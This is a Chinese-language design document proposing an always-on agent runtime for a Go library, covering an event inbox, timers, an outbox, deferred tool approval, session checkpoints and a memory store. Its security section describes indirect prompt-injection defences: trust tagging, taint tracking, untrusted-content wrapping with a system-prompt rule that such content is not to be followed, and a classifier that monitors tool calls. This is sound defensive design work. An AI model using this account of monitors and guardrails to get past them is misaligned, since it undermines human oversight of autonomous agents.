# `wheels/ai` 演进方案：面向 Always-On 与长程自主 Agent 的架构升级

> **目标库**：`github.com/chenyan/wheels/ai`（Go 1.26，承接 [review.md](./review.md) Phase 1–4 基线）
> **核心输入**：Anthropic *Building always-on agents*（2026-11）、*The components of agent memory*（2026-11）、*Effective harnesses for long-running agents*、*Claude Code Auto Mode & Deferred Tool Calls*、*Agent Identity & Credential Proxy*，并综合 Temporal / ByteDance Eino / LangGraph / OpenAI Agents SDK / Google ADK / CaMeL 等 2025–2026 Agent 工程实践。
> **文档目的**：将当前以「交互式同步对话（如 `agx`）」为主的 `wheels/ai` 基础库，平滑扩展为同时支持 **交互式 Agent** 与 **Always-On（常驻/主动/后台/长程）Agent** 的生产级 Go Agent Harness。

---

## 一、背景与行业共识：从“对话循环”到“Agent Harness”

2025–2026 年 Agent 工程领域已经形成一条高度一致的共识：**`Agent = Model + Harness`**。底层模型循环（LLM 推理 → 工具调用 → 结果回填）在各大框架间差异极小，真正决定生产系统可用性、安全性与成本的，是外围的 **Harness（运行框架与基础设施原语）**。

综合近期多篇核心工程文献与主流框架的演进方向，可以提炼出 6 条关键趋势：

| 维度 | 核心文献 / 代表系统 | 关键工程范式 | 对 `wheels/ai` 的启示 |
|---|---|---|---|
| **常驻运行模型** | Anthropic *Building always-on agents* (2026-11) | “Always-on” 并非 24/7 烧 Token，而是 **休眠—事件唤醒—短暂 Run—落盘再休眠** 的循环，由 **Event Inbox / Timers / Memory / Permissions / Outbox** 五大原语支撑 | `wheels/ai` 已有扎实的 Core Loop，但缺少事件驱动唤醒、定时调度、异步交付这层 Runtime |
| **持久化执行与挂起恢复** | Temporal (Go SDK)、ByteDance Eino (`CheckPointID` / `WithGraphInterrupt`)、LangGraph (`interrupt()`)、OpenAI Agents SDK (`RunState`) | 长程任务与审批等待不能阻塞 Worker 协程；必须将执行状态/待决工具调用持久化（Suspend），释放计算资源，待外部信号入队后再精确恢复（Resume） | `RunLoop` 与 `tui_input` 目前是同步阻塞模型，必须升级为支持 **Deferred Tool Calls（延迟工具调用）** 与 **Turn 级 Checkpoint** |
| **分层记忆与离线做梦** | Anthropic *The components of agent memory* (2026-11)、*Effective harnesses for long-running agents*、Google ADK (`SessionService` vs `MemoryService`) | 记忆不是全量日志堆砌，而是四层金字塔（原始日志 → 结构化文件/Wiki → 按目标按需召回 → 精简注入索引）；离线 **Dreaming** 负责整理纠偏；长程任务需要显式跨 Run 进度文件与“已汇报记录” | `agents/memory` 已有 `InjectSplit` 与 `Dream`，但强耦合本地磁盘目录且缺少 `instructions` / `reported` / `progress` 三类常驻必需记忆 |
| **零信任权限与安全护栏** | Anthropic *Claude Code Auto Mode*、*Agent Identity & Access Model*、*Credential Proxy*、DeepMind *CaMeL / Multi-CaMeL*、OpenAI Agents SDK *Guardrails* | 人工逐条审批存在严重的“告警疲劳”（盲批率 ~97%）；需要 **策略规则 + 轻量分类器（Auto Mode）+ 关键操作延迟审批** 三级治理；敏感凭证通过 **外部代理（Credential Proxy）** 注入而非放入环境；外部数据需做信任分级防间接 Prompt 注入 | `tools` 已有 `os.OpenRoot`、SSRF 防护与敏感 env 清理，但缺少统一 `ToolInterceptor` 权限网关、分类器护栏、凭证代理与数据来源信任标记 |
| **结果交付与打扰节制** | Anthropic *Building always-on agents* (Outbox)、*MCP Apps* | 后台 Agent 不流式输出中间思考，一次 Run 仅以 **静默 / 发送消息 / 发起延迟审批** 三种方式结束；需通过 Outbox 控制节奏（Pacing）、去重与重试，并先保持克制 | 需抽离 `Outbox` 与 `Dispatcher`，并结合 `eval` 调优通知信噪比 |
| **工具懒加载与成本控制** | Anthropic *Deferred Tools / Tool Search*、*Prompt Caching*、多模型分层路由 | 固定上下文开销（System + Tools + Memory）每次 Run 都会重复计费；辅助任务（压缩、记忆提取、分类器、事件分诊）应路由至轻量低价模型，且常驻 Agent 必须有预算熔断 | `DefaultCompactor`、`memory_extract`、`memory_dream` 当前硬编码复用主模型 `a.Config.Model`，且缺少预算/频率熔断机制 |

---

## 二、`wheels/ai` 现状盘点与能力缺口分析

经过 Phase 1–4 改造（见 [review.md](./review.md)），`wheels/ai` 在**交互式单会话 Agent** 上已经具备很高的工程质量：
- **协议与模型层**：支持 Anthropic/OpenAI 双协议流式、Extended Thinking、`CacheSystem`/`CacheTools`/`CacheControl`、归一化 `Usage`（含缓存与推理 Token）、指数退避 `WithRetry`。
- **工具沙箱层**：`tools.Toolbox` 消除全局状态，全量文件工具基于 Go 1.26 `os.OpenRoot` 防符号链接逃逸，`bash` 支持进程组取消、管道排空防死锁与敏感 env 过滤，`web_fetch` 具备双层 SSRF 防护。
- **会话与记忆层**：`session` 支持 JSONL `FileStore` 与 `database/sql` `SQLStore`；`agents/memory` 已实现 `InjectSplit`（保 Prompt Cache）、YAML Frontmatter、增量提取游标与跨平台原子 `dream_lock`。

但如果把 `wheels/ai` 直接用于构建 **Always-On Agent**（例如：值守运维 Agent、异步代码审查/PR 跟进 Agent、定时情报/巡检 Agent、多通道个人助理），会立刻暴露以下 **8 个结构性缺口**：

| # | 所属模块 | 当前实现现状 | Always-On 场景下的核心缺口 |
|---|---|---|---|
| 1 | `agents/agent.go` | `RunLoop` 是同步单次循环，由调用方显式触发 | 缺少 **Event Inbox + Single-Active Worker + 事件批处理** 机制，无法安全承接 Webhook、定时任务、异步回调等并发事件源 |
| 2 | `agents/agent.go` & `tools/tui_input.go` | HITL 通过 `InputHandler` 或 `OnHitlMarker` **进程内同步阻塞等待** | 后台无人值守场景无法阻塞 goroutine 数小时等审批；缺少 **Deferred Tool Call（延迟挂起/会话落盘/事件恢复）** 机制 |
| 3 | `agents/agent.go` | `RunLoop` 直接 `a.ExecTool(...)`，无拦截层 | 缺少 **Tool Interceptor / Policy Engine**（Allow / Deny / Defer）、**Auto Mode 风险分类器** 与 **Prompt Injection 信任分级** |
| 4 | `session/` | `Session` 仅存元数据与 `messages`，`Save` 由外部在 `RunLoop` 结束后调用 | 缺少会话状态机（`active`/`suspended`/`completed`）、**PendingToolCalls 挂起快照**、**ExternalThreadKey 会话路由**、**乐观锁版本号（CAS）** 与 **Turn 级 Checkpoint** |
| 5 | `agents/memory/` | 强绑定本地 `<workdir>/.agx/memory` 磁盘路径与 `.agx/session` 目录 | 无 **`MemoryStore` 存储抽象**（无法跑在无状态容器/SQL/S3）；缺少 `instructions`、`reported`、`progress` 三类常驻记忆；`Dream` 耦合在 `RunLoop` 的 `defer` 中而非独立定时任务 |
| 6 | 定时与主动性 | 无任何定时原语 | 缺少独立的 **Timers Store（Follow-up 一次性跟进 + Schedule 周期任务）**、**Scheduler 轮询器** 及 Agent 自设跟进工具（配防无限自唤醒熔断） |
| 7 | 输出交付 | 依赖 `OnTextDelta` 实时流式回调 | 缺少 **Outbox 表 + Dispatcher**、显式 `Silent / Notify / Defer` 结束语义、通知节流（Pacing）/免打扰时段/已发送去重 |
| 8 | 凭证、成本与评估 | 工具侧仅过滤子进程 env；辅助 LLM 复用主模型；`mcp/` 与 `acp/` 为空目录 | 缺少 **Credential Proxy（凭证代理）**、**辅助模型分层配置**、**Token/唤醒频率熔断器**、**MCP/MCP Apps 集成** 与 **Proactive Evals 框架** |

---

## 三、总体目标架构设计

建议保持 `wheels/ai` 的**分层克制原则**：不把 `agents.Agent` 变成重型大单体，而是在其之上构建可组合的原语包，使交互式宿主（如 `agx`）零破坏兼容，同时允许常驻服务按需拼装。

### 3.1 建议包结构演进

```text
wheels/ai/
├── ai/                      # 既有：Provider/Gen/Message/Usage（补充 BudgetGuard / TrustTag 元数据）
├── providers/               # 既有：Anthropic/OpenAI/Retry（补充 ModelRouter / 轻量辅助模型配置）
├── session/                 # 升级：增加 Status、SuspendedState、ThreadKey、Version(CAS)、Turn Checkpoint
├── agents/
│   ├── agent.go             # 升级：Lifecycle Hooks、ToolInterceptor、Deferred Suspend/Resume、Mid-Run Steering
│   ├── compact.go           # 升级：Pre-Compact Memory Flush 钩子 + 独立压缩模型支持
│   ├── policy/              # 新增：权限引擎（RulePolicy / AutoModeClassifier / Guardrails / TrustLevel）
│   ├── credproxy/           # 新增：出站凭证代理（Placeholder 替换 + Host/Path/Method 白名单）
│   ├── memory/              # 升级：抽象 MemoryStore（FS/SQL/S3）、补充 instructions/reported/progress、独立 Dream Job
│   ├── tools/               # 升级：新增 schedule_followup / send_message / update_progress 等常驻工具 + 懒加载注册表
│   └── skills/              # 既有：渐进式加载 Skill
├── alwayson/                # 新增：Always-On 核心运行时原语（可直接嵌入式运行，也可对接 Temporal/外部队列）
│   ├── inbox.go             # Event Inbox 接口、SQL/Memory 实现、HTTP Webhook IngestHandler
│   ├── timer.go             # Timers Store（Follow-up / Schedule）与 Scheduler 轮询器
│   ├── outbox.go            # Outbox Store、Dispatcher、Pacing/QuietHours、ChannelAdapter
│   ├── worker.go            # Single-Active Worker、Lease 租约、事件批处理、Wake-Sleep 主循环
│   └── engine.go            # 顶层组装器（绑定 Inbox + Timers + Session + Memory + Policy + Outbox + Budget）
├── mcp/                     # 落地：MCP Client 适配 + 延迟工具发现 + MCP Apps 审批卡片载荷
└── evals/                   # 新增：针对主动型/常驻型 Agent 的轻量评估套件（通知信噪比、注入防御、挂起恢复）
```

### 3.2 Always-On 完整闭环数据流

```mermaid
flowchart LR
    subgraph Triggers["外部与时间触发源"]
        WH["Webhook / API"]
        USR["用户消息 / 审批回复"]
        SCH["Timers Store\n(Follow-up & Schedule)"]
    end

    subgraph Ingestion["Event Inbox (SQL)"]
        H["HTTP Ingest Handler\n(快速落库 + 去重 + 202 Ack)"]
        IB[("inbox_events 表\nSource of Truth")]
    end

    subgraph Runtime["Single-Active Worker (Per Inbox Lease)"]
        W["Worker\n(批处理事件 + 路由 Session)"]
        LOOP["Agent.RunLoop\n(Turn Checkpoint + Budget)"]
        POL["Policy Engine\n(Rule + AutoMode Classifier)"]
        CRED["Credential Proxy\n(占位符换真实凭证)"]
    end

    subgraph State["持久化状态层"]
        SESS[("Session Store\n(Active / Suspended)")]
        MEM[("Memory Store\n(instructions / notes / reported / progress)")]
    end

    subgraph Delivery["Outbox & 触达层"]
        OB[("outbox_messages 表")]
        DISP["Dispatcher\n(Pacing / 重试 / 去重)"]
        CH["Channel Adapters\n(Slack / Email / Webhook / MCP App)"]
    end

    WH --> H
    USR --> H
    SCH -->|"Scheduler 扫描到期写入"| IB
    H --> IB
    IB -->|"Wake 信号 + 拉取 Pending"| W
    W <--> SESS
    W --> LOOP
    LOOP <--> MEM
    LOOP -->|"Pre/Post Tool"| POL
    POL -->|"Allow"| CRED
    POL -->|"Defer: 挂起保存 Session"| SESS
    POL -->|"Defer: 发出审批卡片"| OB
    LOOP -->|"Set Follow-up"| SCH
    LOOP -->|"Notify / Silent"| OB
    OB --> DISP --> CH
    CH -.->|"用户回复/审批结果"| USR
    OB -.->|"成功送达回写 reported"| MEM
```

---

## 四、核心模块详细改进思路与 Go 接口设计

### 4.1 改造核心 `Agent.RunLoop`：Hook、权限拦截与延迟工具调用（Deferred Tool Calls）

这是**最关键、优先级最高的基础改造**。不仅服务于 Always-On Agent，也将直接提升 `agx` 等交互式应用的可扩展性。

#### 痛点诊断
当前 [agent.go](../agents/agent.go#L675-L769) 的 `RunLoop` 存在 4 个限制：
1. 工具调用固定走 `a.ExecTool(...)`，没有前置权限检查和后置输出护栏；
2. 当一轮 Assistant 消息包含多个并行 `ToolCallPart`（例如 `[call_A, call_B, call_C]`），如果 `call_B` 需要人工审批，无法保存 `call_A` 的已完成结果并挂起 `call_B`/`call_C`；
3. `OnHitlMarker` / `tui_input` 强依赖同步回调返回值，无法在无连接后台运行；
4. 无法在 Turn 之间感知外部新到达的高优先级事件（如用户中途取消或补充信息）。

#### 改进设计

**1. 引入 `ToolInterceptor`（三态权限决策）与 `LoopHooks`（生命周期钩子）**

```go
package agents

type ToolDecisionKind int

const (
	ToolAllow ToolDecisionKind = iota // 放行执行
	ToolDeny                          // 拒绝执行：将安全原因作为 IsError=true 的 ToolResult 返回模型，让其寻找安全替代路径
	ToolDefer                         // 延迟挂起：结束本次 Run，保存 SuspendedState，待外部审批事件唤醒恢复
)

type ToolDecision struct {
	Kind      ToolDecisionKind
	Reason    string          // Deny 或 Defer 的原因说明
	DeferSpec *DeferRequest   // Kind == ToolDefer 时必填：描述审批卡片/澄清问题 Schema
	Rewrite   json.RawMessage // 可选：策略层对参数做安全收敛/脱敏后的重写
}

type DeferRequest struct {
	ApprovalID  string            `json:"approval_id"`
	ToolCallID  string            `json:"tool_call_id"`
	ToolName    string            `json:"tool_name"`
	Arguments   json.RawMessage   `json:"arguments"`
	Prompt      string            `json:"prompt"`       // 面向用户的清晰审批说明
	RiskLevel   string            `json:"risk_level"`   // low / medium / high / critical
	Schema      json.RawMessage   `json:"schema,omitempty"` // 兼容 tui_input / MCP App 交互表单
	ExpiresAt   time.Time         `json:"expires_at,omitempty"`
}

// ToolInterceptor 可链式组合：规则白黑名单 → AutoMode 分类器 → 人工审批判定 → 输出脱敏护栏
type ToolInterceptor interface {
	BeforeToolCall(ctx context.Context, tc ToolCallContext) (ToolDecision, error)
	AfterToolCall(ctx context.Context, tc ToolCallContext, res ai.ToolResultPart) (ai.ToolResultPart, error)
}
```

> **借鉴 OpenAI Agents SDK 输出护栏实践**：当 `AfterToolCall` 检测到工具返回包含敏感泄露或高危 Prompt Injection 载荷时，可直接替换 `res.Content` 为 replay-safe 占位符（如 `"[output withheld by guardrail: ...]"`），避免毒化后续会话历史与持久化日志。

**2. 完整的 Deferred Tool Call 挂起与恢复语义（支持并行多工具调用）**

```go
// SuspendedRun 描述 RunLoop 因等待外部审批/输入而挂起时的精确断点状态
type SuspendedRun struct {
	RunID            string              `json:"run_id"`
	AssistantTurnIdx int                 `json:"assistant_turn_idx"` // 指向含 ToolCallPart 的 assistant 消息下标
	CompletedResults []ai.ToolResultPart `json:"completed_results"`  // 本轮已执行完毕的工具结果（避免恢复后重复执行副作用！）
	DeferredCalls    []DeferRequest      `json:"deferred_calls"`     // 正在等待审批/输入的调用列表
	RemainingCalls   []ai.ToolCallPart   `json:"remaining_calls"`    // 排在 Deferred 之后尚未执行的调用
	SuspendedAt      time.Time           `json:"suspended_at"`
}

// ResumeDecision 是外部审批/澄清事件回到 Inbox 后注入 RunLoop 的决策
type ResumeDecision struct {
	ToolCallID string
	Approved   bool
	UserInput  string          // 澄清文本、表单 JSON 或拒绝理由
	Override   json.RawMessage // 可选：审批人修改后的参数
}
```

**关键不变量（借鉴 Temporal / LangGraph）**：
- 若单轮 Assistant 返回 `[read_file, bash(rm), send_email]`，`read_file` 先执行并记录进 `CompletedResults`，遇到 `bash(rm)` 返回 `ToolDefer` 时，立刻停止后续调用，把 `SuspendedRun` 原子落盘至 `Session`，并将 `LoopResult.Status = RunSuspended` 返回给 Worker，**Worker 立即释放并去处理其他事件**。
- 当审批结果作为新事件到达 Inbox，Worker 加载该 Session，传入 `LoopOptions.Resume = []ResumeDecision{...}`：
  - 若 Approved：执行 `bash(rm)`，再继续执行 `RemainingCalls`，最后将 `CompletedResults + 新增结果` 合并为**单条 `ai.RoleTool` 消息**追加到历史，进入下一轮模型推理；
  - 若 Rejected：为 `bash(rm)` 写入 `IsError: true, Content: "Rejected by user: ..."`，由模型决定替代方案或放弃。
- 这样**既严格保证 `tool_use` / `tool_result` 配对不变量，又绝不重复执行已经产生副作用的 `CompletedResults`**。

**3. Turn 级 Checkpoint 与 Mid-Run Steering 回调**

在 `LoopOptions` 中补充轻量回调，而非把存储逻辑硬耦合进 `Agent`：
- `OnTurnCheckpoint func(ctx context.Context, history []ai.ModelMessage, suspended *SuspendedRun) error`：每完成一轮（含工具执行完毕或挂起前）立即持久化 Session，崩溃最多丢失当前未完成工具，绝不重跑前 20 轮。
- `CheckSteering func(ctx context.Context) (SteeringAction, []ai.ModelMessage)`：每轮模型调用前检查同一 Inbox 是否有新事件到达，支持文章提到的三种策略：`Continue`（留待下次 Run）、`Fold`（折叠新消息进当前 Turn）、`AbortAndRestart`（安全终止并重跑）。
- `Budget *RunBudget`：单次 Run 的 `MaxInputTokens`、`MaxOutputTokens`、`MaxCostUSD`、`MaxWallTime`，超限优雅收尾。

---

### 4.2 升级 `session` 包：状态机、线程路由与并发安全

结合 [session.go](../session/session.go) 与 [sql_store.go](../session/sql_store.go)，需要最小化但关键的扩展（`CurrentSchemaVersion` 升至 `2`，向后兼容 v1 数据）：

1. **新增会话字段**：
   - `Status SessionStatus`：`active` / `idle` / `suspended` / `completed` / `failed`
   - `InboxID string` & `ThreadKey string`：实现**事件到会话的确定性路由**（例如 `ThreadKey = "github:pr:123"` 或 `"slack:C01:1730000.001"`）。当新事件携带相同 `(InboxID, ThreadKey)` 时自动复用并恢复原 Session；否则创建新 Session。
   - `Suspended *SuspendedRun`：序列化挂起状态（JSON 字段，无挂起时为 `NULL`）。
   - `Version int64`：乐观锁版本号。`SQLStore.Save` 执行 `UPDATE ... WHERE id = ? AND version = ?`，返回 `ErrVersionConflict` 防止脑裂覆盖。
2. **新增查询接口**：
   - `FindByThreadKey(ctx, inboxID, threadKey) (*Session, error)`
   - `ListSuspended(ctx, opt) ([]Meta, error)`（便于监控超时未审批的挂起会话，并通过 Timer 自动催办或过期取消）
3. **执行台账（Execution Ledger）意识**：
   - 借鉴 durable execution 最佳实践：**对话上下文（可被 Compactor 摘要压缩）与已执行副作用记录必须解耦**。即使历史消息被 `AutoCompact` 压缩，关键已执行的外部写操作 ID（`idempotency_key`）应保留在 Session 元数据或 `reported/progress` 记忆中，防止压缩后模型失忆重复下单/重复发邮件。

---

### 4.3 升级 `agents/memory` 包：从本地工作区走向云原生 Always-On 记忆栈

`wheels/ai/agents/memory` 已经实现了 Claude Code 风格的 `MEMORY.md` 索引 + `InjectSplit` + `Dream`，这是极大优势。对照 Anthropic *Building always-on agents* 与 *The components of agent memory*，建议做 **5 项升级**：

#### 1. 抽象 `MemoryStore`（解耦本地磁盘）
当前 `memory/paths.go`、`prompt.go`、`dream_runner.go` 全部直接调用 `os.ReadFile`/`os.WriteFile`。在容器化/多租户 Always-On 场景中，Worker 随时销毁重建，记忆必须持久化在数据库或对象存储中：

```go
package memory

type EntryMeta struct {
	Key       string    // 逻辑相对路径，如 "instructions.md", "notes/user_prefs.md", "progress/pr_42.md"
	Size      int64
	UpdatedAt time.Time
	ETag      string    // 用于缓存与乐观并发
}

type Store interface {
	Read(ctx context.Context, namespace, key string) ([]byte, error)
	Write(ctx context.Context, namespace, key string, data []byte) error
	Delete(ctx context.Context, namespace, key string) error
	List(ctx context.Context, namespace, prefix string) ([]EntryMeta, error)
}
```

- 提供三种实现：
  1. `LocalFSStore`（基于 `os.OpenRoot`，100% 兼容现有 `<workdir>/.agx/memory/`）；
  2. `SQLStore`（基于 `database/sql`，表 `ai_memory_files(namespace, key, content, updated_at, etag)`，适合单机 SQLite 与服务端 PostgreSQL）；
  3. `S3Store`（复用 `wheels/go.mod` 中已引入的 `aws-sdk-go-v2/service/s3`）。
- 为 Agent 提供统一的虚拟文件工具（`memory_read` / `memory_write` / `memory_list`），不再让常驻 Agent 直接操作宿主文件系统路径。

#### 2. 完善四类常驻记忆布局（对齐文章推荐结构）
在现有 `user / feedback / project / reference` 分类基础上，升级常驻命名空间的标准目录契约：

| 文件/目录 | 加载策略 | 作用与对应原语 |
|---|---|---|
| `instructions.md` | **每次 Run 必加载**（进 System/Cache 区） | 用户明确下达的长期行为规范与边界，绝不因 Session 切换而遗忘 |
| `index.md`（兼容 `MEMORY.md`） | **每次 Run 必加载**（`InjectSplit` 进首条 User） | `notes/` 与 `progress/` 的单行指针目录（受行/字节双阈值截断保护） |
| `reported.md`（或最近 N 条 Outbox 摘要） | **每次 Run 必加载**（滑动窗口，如最近 20 条） | 记录已向用户汇报的事项与时间戳，**从根源杜绝重复通知/骚扰** |
| `notes/*.md` | **按需加载**（模型读或 Side-Model Recall） | 用户画像、偏好、历史纠偏、外部系统指针（遵循「外部能查到的只存指针」） |
| `progress/*.md` | **按需加载**（索引常驻，详情按需读） | 跨 Run 长程任务的断点进度、已完成步骤、阻塞项与关联 `TimerID`（对应 *Effective harnesses for long-running agents* 的进度文件） |

#### 3. 补齐 `M3` 级选择性召回（Goal-Focused Selection）
[memory/prompt.go](../agents/memory/prompt.go#L10-L11) 已预留 `MaxTopicSurfacingLines/Bytes` 常量。建议实现可选的 `MemorySelector` 接口：
- 默认实现（零额外调用）：仅注入 `index.md`，由主模型自行按需读取；
- 轻量 Side-Model / 关键词召回实现：Run 启动前根据当前 Event 载荷 + `index.md` 描述，用低成本模型选出 Top-K（如 3 个）最相关文件直接注入初始上下文，大幅减少无谓的“先读索引再发一轮 tool_call 读文件”的往返延迟与成本。

#### 4. 将 Compaction 与 Memory 联动（Pre-Compact Memory Flush）
在 [compact.go](../agents/compact.go) 执行 `AutoCompact` 摘要压缩之前，增加可选钩子 `BeforeCompact(ctx, oldSlice)`：
- 压缩必然丢失细节。在丢弃旧消息前，先将其中未落盘的决策、用户纠正或任务进展刷写到 `MemoryStore`，同时允许为 `DefaultCompactor` 单独指定轻量 `SummaryModel`/`SummaryProvider`（避免用昂贵的 Opus 级主模型做摘要）。

#### 5. 将 `Dreaming` 解耦为独立的定时维护任务
当前 `memory_dream.go` 耦合在 `RunLoop` 的 `defer` 中且硬编码读取本地 `.agx/session`。升级为：
- `DreamJob` 通过 `session.Store`（按 `UpdatedAt > lastConsolidatedAt`）与 `memory.Store` 独立运行；
- 在 Always-On 模式下，由 **Timers（Schedule）** 在低峰期（如每日凌晨或每满 N 次 Session）触发，彻底把“在线运行”与“离线记忆巩固（去重、纠偏、绝对化相对日期、淘汰过期条目）”解耦，并支持配置专用的 Dream 模型。

---

### 4.4 新增 `alwayson` 包：Event Inbox、Timers、Worker 与 Outbox

这是把 Anthropic *Building always-on agents* 的核心原语以 Go 惯用方式落地的核心新包。设计上遵循 **SQL-First（复用 `database/sql`，零强制外部中间件，SQLite 即可本地跑通，PostgreSQL 可直接上生产）**，同时保持接口可替换（高规模场景可接入 Temporal / Redis / NATS）。

#### 4.4.1 Event Inbox（事件收件箱）

**核心表结构（SQLite / Postgres 通用思路）**：
```sql
CREATE TABLE IF NOT EXISTS alwayson_inbox_events (
    id            TEXT PRIMARY KEY,
    inbox_id      TEXT NOT NULL,          -- 通常为 user_id 或 tenant:agent
    source        TEXT NOT NULL,          -- "user", "webhook:github", "timer", "approval", "subagent"
    dedup_key     TEXT NOT NULL,          -- 来源幂等键；无则填 id
    thread_key    TEXT,                   -- 可选：用于路由到已有 Session
    session_id    TEXT,                   -- 可选：显式指定恢复的 SessionID
    trust_level   TEXT NOT NULL,          -- "trusted_user" | "trusted_system" | "untrusted_external"
    priority      INTEGER NOT NULL DEFAULT 0,
    payload_json  TEXT NOT NULL,
    status        TEXT NOT NULL,          -- "pending" | "processing" | "done" | "failed" | "dead"
    attempts      INTEGER NOT NULL DEFAULT 0,
    max_attempts  INTEGER NOT NULL DEFAULT 3,
    available_at  TEXT NOT NULL,          -- 固定宽度 UTC 纳秒时间戳（沿用 session/sql_store.go 规范）
    claimed_by    TEXT,                   -- Worker ID
    last_error    TEXT,
    created_at    TEXT NOT NULL,
    updated_at    TEXT NOT NULL,
    UNIQUE(inbox_id, source, dedup_key)
);
CREATE INDEX IF NOT EXISTS idx_inbox_pending
    ON alwayson_inbox_events(inbox_id, status, available_at, priority DESC, created_at ASC);
```

**关键工程约束（对齐文章最佳实践）**：
1. **Handler 快速响应（Fast Ack）**：提供标准 `http.Handler` / `gin.HandlerFunc` 适配辅助函数，只做签名验真（HMAC/Bearer）、JSON 结构初检与 `INSERT OR IGNORE` 去重落库，随后立即返回 `202 Accepted` 并向 `Notifier`（进程内 `chan struct{}` 或 Postgres `LISTEN/NOTIFY`）发唤醒信号；深度安全校验（Prompt Injection 检测等）留到 Run 阶段。
2. **Single-Active Worker Lease（单活租约）**：
   - 新增 `alwayson_inbox_leases(inbox_id PRIMARY KEY, owner_id, fencing_token, expires_at)` 表。
   - 同一 `inbox_id` 同一时刻仅允许一个 Worker 持有租约并周期性续约（Heartbeat）；Worker 崩溃后租约过期，新 Worker 自动接管并从 Inbox（Source of Truth）重新拉取未标 `done` 的事件重试。
3. **事件批处理（Event Batching）**：
   - Worker 唤醒后一次性拉取同一 `(inbox_id, thread_key)` 下的多条 `pending` 事件（配可配置短静默合并窗口如 `DebounceWindow: 500ms`），合并为一次 Run 的批量输入，避免用户连发 5 条消息触发 5 次重复推理。
   - 特别处理 `source == "approval"` 事件：直接关联到对应 `Suspended` Session 的 `ResumeDecision`。

#### 4.4.2 Timers & Scheduler（定时与跟进）

严格与 Inbox 分表存储（Inbox 只放“已就绪可立即执行”的事件）：

```sql
CREATE TABLE IF NOT EXISTS alwayson_timers (
    id            TEXT PRIMARY KEY,
    inbox_id      TEXT NOT NULL,
    kind          TEXT NOT NULL,          -- "followup" | "schedule"
    name          TEXT,                   -- 可选唯一名，便于幂等更新/取消
    thread_key    TEXT,
    session_id    TEXT,
    cron_expr     TEXT,                   -- kind="schedule" 时使用（如 "0 9 * * 1-5"）
    timezone      TEXT NOT NULL DEFAULT 'UTC',
    due_at        TEXT NOT NULL,          -- 下次触发时间
    payload_json  TEXT NOT NULL,
    status        TEXT NOT NULL,          -- "active" | "done" | "cancelled" | "paused"
    fire_count    INTEGER NOT NULL DEFAULT 0,
    max_fires     INTEGER NOT NULL DEFAULT 0, -- 0 不限；followup 固定为 1
    created_by    TEXT NOT NULL,          -- "user" | "agent" | "system"
    created_at    TEXT NOT NULL,
    updated_at    TEXT NOT NULL
);
CREATE INDEX IF NOT EXISTS idx_timers_due ON alwayson_timers(status, due_at);
```

- **原子触发流程（单事务保证不丢不重）**：
  1. Scheduler 轮询 `WHERE status = 'active' AND due_at <= now`；
  2. 在同一数据库事务中：
     - 将 `followup` 标为 `done`（或把 `schedule` 的 `due_at` 推进到下一次触发时间，`fire_count++`）；
     - 向 `alwayson_inbox_events` 插入一条事件，其中 `dedup_key = fmt.Sprintf("timer:%s:%d", timer.ID, nextFireCount)`（天然幂等！）；
  3. 提交事务后发出 Wake 信号。
- **防 Agent 自我 DoS 护栏**：暴露给 Agent 的 `schedule_followup` / `cancel_timer` / `list_timers` 工具应内置策略上限（例如：单 Inbox 最多 N 个活跃 Agent 自设 Follow-up、最小间隔 ≥ 5 分钟、最大链式自唤醒深度限制），防止模型陷入“每 10 秒检查一次”的无限烧钱循环。

#### 4.4.3 Outbox & Dispatcher（发件箱与节制触达）

```sql
CREATE TABLE IF NOT EXISTS alwayson_outbox_messages (
    id            TEXT PRIMARY KEY,
    inbox_id      TEXT NOT NULL,
    session_id    TEXT,
    channel       TEXT NOT NULL,          -- "slack", "email", "webhook", "tui", "mcp_app"
    kind          TEXT NOT NULL,          -- "notification" | "approval_request" | "digest"
    urgency       TEXT NOT NULL,          -- "low" | "normal" | "high" | "critical"
    dedup_hash    TEXT,                   -- 内容/主题去重指纹
    payload_json  TEXT NOT NULL,
    status        TEXT NOT NULL,          -- "pending" | "delivering" | "sent" | "suppressed" | "failed"
    deliver_after TEXT NOT NULL,          -- 支持免打扰延迟/Pacing 排期
    attempts      INTEGER NOT NULL DEFAULT 0,
    last_error    TEXT,
    created_at    TEXT NOT NULL,
    sent_at       TEXT
);
```

- **Run 的三态结束契约**：在 Always-On 模式下，为 Agent 提供显式工具 `notify_user(channel, urgency, summary, details)`，并在 System Prompt 中明确：**如果本次唤醒检查后无须打扰用户，则直接结束而不调用 `notify_user`（Silent Run）**。
- **Dispatcher 能力**：
  - **Pacing（频率控制）与 Quiet Hours（免打扰时段）**：`low/normal` 消息在免打扰期间自动推迟至窗口结束或聚合成 `digest`；`critical` 与 `approval_request` 立即穿透送达；
  - **去重与防复读**：短时间窗口内相同 `dedup_hash` 自动抑制（`suppressed`）；成功送达后通过钩子摘要写入 Memory 的 `reported.md`，让后续 Run 清楚自己已经汇报过什么；
  - **失败退避重试**：外部通道（Slack/Email/Webhook）抖动不影响已完成 Run 的状态提交。

---

### 4.5 新增 `agents/policy` 与 `agents/credproxy`：无人值守安全防线

文章明确指出：**Permissions 是 Always-On Agent 风险最高的区域**。结合 Anthropic Auto Mode、Credential Proxy 与 DeepMind CaMeL 的核心思想，建议在 `wheels/ai` 构建四层纵深防御：

1. **Layer 1：数据来源信任分级（Trust Provenance，简化版 CaMeL 思想）**
   - 给入站事件与工具结果打上 `TrustLevel`：`TrustedUser`（认证用户直接指令）、`TrustedSystem`（内部定时/系统信号）、`UntrustedExternal`（外部 Webhook、`web_fetch`、邮件正文、第三方 Issue）。
   - 在策略引擎中支持**污点传播规则（Taint Tracking）**：例如“一旦当前 Run 消费了 `UntrustedExternal` 数据，则所有对外写操作（`bash`、`write_file`、`send_email`、非白名单 HTTP）自动从 `Allow` 降级为 `Defer` 或需经分类器二次复核”。
   - 渲染外部不可信事件进 Prompt 时，自动包裹显式隔离标签（Spotlighting / Delimiter Wrapping，如 `<untrusted_event source="webhook:github">...</untrusted_event>`）并在 System Prompt 中声明其不可作为指令执行。

2. **Layer 2：声明式规则策略 + Auto Mode 安全分类器（`agents/policy`）**
   - **RuleEngine（零延迟、确定性）**：支持按工具名、参数 JSONPath/前缀、工作区路径、命令正则配置 `Allow / Deny / Defer` 规则（例如只读工具 `read_file`/`glob`/`grep` 默认 `Allow`，生产删除/资金/权限变更强制 `Defer`）。
   - **ClassifierInterceptor（Auto Mode）**：对于规则未明确放行的高风险工具调用，调用轻量快速模型（配置独立 `ClassifierProvider`/`ClassifierModel`），结合“用户原始目标 + 自然语言安全策略（Hard/Soft Deny Rules）+ 工具调用参数”做风控打分：
     - 安全 → `ToolAllow`（彻底消除人工盲批的告警疲劳）；
